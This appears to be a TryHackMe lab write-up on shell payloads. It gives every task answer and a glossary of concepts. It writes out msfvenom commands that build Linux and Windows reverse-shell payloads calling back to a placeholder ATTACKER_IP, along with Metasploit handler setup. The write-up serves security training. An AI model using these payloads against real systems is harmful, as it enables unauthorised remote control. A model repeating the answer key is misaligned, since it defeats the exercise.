# Shell Payload Generation & Delivery

> TryHackMe Premium Room — Cybersecurity Learning Path

## Overview

This room explores how to generate, customize, and deliver shell payloads using tools such as MSFVenom, Metasploit, and webshells.

It focuses on creating payloads for different operating systems, understanding staged and stageless payloads, configuring listeners, and deploying payloads in controlled penetration testing environments.

## Learning Objectives

- Generate custom shell payloads using MSFVenom.
- Understand staged and stageless payloads.
- Configure Metasploit's multi/handler.
- Manage incoming Meterpreter sessions.
- Understand webshells and their functionality.
- Generate and deploy payloads on Linux and Windows systems.

## Tasks and Answers

### Task 1 — Introduction

No answer needed.

### Task 2 — Common Shell Payloads

1. `named pipe`
2. `System.Net.Sockets.TCPClient`
3. `/dev/tcp`

### Task 3 — MSFVenom

1. `linux/x64/shell_reverse_tcp`
2. `-i`
3. `meterpreter`

### Task 4 — Metasploit multi/handler

1. `use multi/handler`
2. `-j`
3. `sessions -i`

### Task 5 — Webshells

1. `shell_exec`
2. `POST`
3. `php-reverse-shell.php`

### Task 6 — Practical Exercises: Linux

1. `-f elf`
2. `Sending stage`

### Task 7 — Practical Exercises: Windows

1. `sysinfo`

### Task 8 — Conclusion

No answer needed.

## Key Concepts and Tools

| Concept / Tool | Description |
|---|---|
| Payload | Code designed to execute an action on a target system. |
| Reverse Shell | A shell where the target initiates a connection back to the attacker. |
| Staged Payload | A small initial payload that downloads or receives additional components. |
| Stageless Payload | A self-contained payload containing all required components. |
| MSFVenom | Metasploit utility for generating payloads in different formats. |
| Multi/Handler | Metasploit module used to receive and manage incoming payload connections. |
| Meterpreter | An advanced Metasploit payload providing interactive post-exploitation capabilities. |
| Webshell | A script hosted on a web server that allows command execution through HTTP requests. |
| Named Pipe | An inter-process communication mechanism that can be used to connect shell input and output. |

## Important Commands

### Generate a Linux Reverse Shell Payload

```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f elf -o shell.elf
```

### Generate a Windows Reverse Shell Payload

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f exe -o shell.exe
```

### Configure a Metasploit Handler

```text
use multi/handler
set payload linux/x64/shell_reverse_tcp
set LHOST ATTACKER_IP
set LPORT 4444
exploit -j
```

### List Active Sessions

```text
sessions -l
```

### Interact with a Session

```text
sessions -i SESSION_ID
```

## Disclaimer

This write-up was created for educational purposes as part of the TryHackMe training platform.

Payload generation and deployment techniques should only be performed in authorized lab environments or on systems for which explicit permission has been granted.

## Room Link

[TryHackMe — Shell Payload Generation & Delivery](https://tryhackme.com/)
